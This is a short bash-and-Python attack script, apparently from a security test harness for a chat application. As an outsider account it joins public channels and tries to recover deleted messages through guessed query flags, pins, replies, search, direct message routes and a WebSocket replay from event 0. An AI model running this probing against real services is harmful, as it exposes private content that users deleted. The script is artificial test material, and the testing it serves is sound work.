#!/usr/bin/env bash
# ATTACK: recover deleted messages from the places a delete does not reach.
# RULE:   a deleted message disappears for everyone (members too).
# WHY IT MAY WORK: a delete usually flips one flag on the message row. Copies of the text can
#         survive in the tombstone the list still returns, in the pin record, in search, in a
#         single-message route, and in the event log that WebSocket resume replays.
# HOW:    join every public channel a stranger is allowed to join, then look for deleted text in
#         the message list (plain and with include flags), pins, replies, search, a direct
#         GET of each message id, and a WebSocket resume from event 0.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
mine = []
for cid in channel_ids():
    if not alive(): break
    if 200 <= post(f"/api/channels/{cid}/join", t).status < 300:
        mine.append(cid)
for cid in mine:
    if not alive(): break
    for q in ("", "?include_deleted=1", "?deleted=1", "?show_deleted=true", "?with_deleted=1"):
        get(f"/api/channels/{cid}/messages{q}", t)
    get(f"/api/channels/{cid}/pins", t)
frames = []
for cid in mine:
    frames += [{"type": "subscribe", "channel_id": num(cid)},
               {"type": "resume", "channel_id": num(cid), "since_event_id": 0}]
if frames:
    ws_collect(t, frames, seconds=5)
for mid in message_ids():
    if not alive(): break
    get(f"/api/messages/{mid}", t)
    get(f"/api/messages/{mid}/replies", t)
for q in ("FLAG", "deleted", "a"):
    get(f"/api/search?q={q}&include_deleted=1", t)
PY
